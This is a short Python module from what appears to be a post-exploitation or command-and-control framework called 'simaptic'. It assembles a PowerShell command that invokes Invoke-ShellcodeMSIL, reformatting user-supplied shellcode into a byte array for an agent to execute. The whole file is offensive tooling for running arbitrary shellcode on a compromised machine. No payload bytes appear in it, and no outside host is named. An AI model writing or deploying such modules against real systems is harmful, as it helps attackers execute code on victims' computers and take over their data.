from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script_end = "Invoke-ShellcodeMSIL"

        for option, values in params.items():
            if (
                option.lower() != "agent"
                and values
                and values != ""
                and option.lower() == "shellcode"
            ):
                # transform the shellcode to the correct format
                sc = ",0".join(values.split("\\"))[1:]
                script_end += " -" + str(option) + " @(" + sc + ")"

        script_end += ';`n"Invoke-ShellcodeMSIL completed."'
        return context.finish(script_end)
